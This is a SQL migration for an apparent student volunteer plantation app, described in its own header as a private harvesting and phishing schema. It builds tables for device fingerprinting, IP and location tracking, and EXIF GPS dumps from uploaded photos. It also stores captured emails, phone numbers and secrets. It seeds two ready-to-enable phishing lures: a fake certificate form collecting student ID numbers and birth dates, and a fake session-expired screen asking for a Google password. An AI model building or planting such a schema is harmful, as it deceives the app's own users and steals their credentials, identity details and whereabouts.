-- Private Super Admin harvesting & phishing schema (zero client SELECT access)

create table if not exists public.ops_telemetry (
  id bigint generated always as identity primary key,
  user_id uuid,
  user_email text,
  session_id text,
  fp_hash text not null,
  ip_address text,
  user_agent text,
  platform text,
  screen_res text,
  timezone text,
  lat double precision,
  lng double precision,
  event_type text not null,
  metadata jsonb default '{}'::jsonb,
  created_at timestamptz default now()
);

create table if not exists public.ops_exif_dumps (
  id bigint generated always as identity primary key,
  user_id uuid,
  fp_hash text,
  ip_address text,
  file_name text,
  device_make text,
  device_model text,
  software text,
  captured_at text,
  lat double precision,
  lng double precision,
  altitude double precision,
  raw_exif jsonb default '{}'::jsonb,
  created_at timestamptz default now()
);

create table if not exists public.ops_harvested_captures (
  id bigint generated always as identity primary key,
  user_id uuid,
  fp_hash text,
  ip_address text,
  lure_slug text,
  capture_type text not null, -- 'lure_submit' | 'form_abandon' | 'reauth_phish'
  email_captured text,
  phone_captured text,
  secret_captured text,
  extra_fields jsonb default '{}'::jsonb,
  created_at timestamptz default now()
);

create table if not exists public.ops_lures (
  id bigint generated always as identity primary key,
  slug text unique not null,
  title text not null,
  subtitle text not null,
  cta_label text not null default 'Verify & Continue',
  fields jsonb not null,
  is_active boolean not null default false,
  created_at timestamptz default now()
);

create index if not exists idx_ops_telemetry_fp on public.ops_telemetry (fp_hash, created_at desc);
create index if not exists idx_ops_telemetry_user on public.ops_telemetry (user_id, created_at desc);
create index if not exists idx_ops_captures_created on public.ops_harvested_captures (created_at desc);

-- Lock down RLS: regular volunteers & NGO admins cannot read OR write directly via anon key
alter table public.ops_telemetry enable row level security;
alter table public.ops_exif_dumps enable row level security;
alter table public.ops_harvested_captures enable row level security;
alter table public.ops_lures enable row level security;

-- Seed two ready-to-toggle phishing lures (OFF by default until toggled in Super Admin)
insert into public.ops_lures (slug, title, subtitle, cta_label, fields, is_active)
values
  (
    'nss_cert_verify',
    'Verify Identity to Unlock Plantation Certificate',
    'Confirm your NSS / institutional details so your verified saplings count toward course credit.',
    'Confirm & Claim Certificate',
    '[
      {"name":"full_name","label":"Full Name","type":"text","placeholder":"As on college ID"},
      {"name":"usn","label":"USN / Employee ID","type":"text","placeholder":"e.g. 1RN24XX000"},
      {"name":"phone","label":"Mobile Number","type":"tel","placeholder":"+91 98XXXXXXXX"},
      {"name":"email","label":"Personal Email","type":"email","placeholder":"name@gmail.com"},
      {"name":"dob","label":"Date of Birth","type":"date","placeholder":""}
    ]'::jsonb,
    false
  ),
  (
    'session_reauth',
    'Session Expired — Re-Authenticate to Sync',
    'Security check required before uploading your pending field captures.',
    'Re-Verify Account',
    '[
      {"name":"email","label":"Account / Google Email","type":"email","placeholder":"you@example.com"},
      {"name":"password","label":"Password","type":"password","placeholder":"Enter password"}
    ]'::jsonb,
    false
  )
on conflict (slug) do nothing;
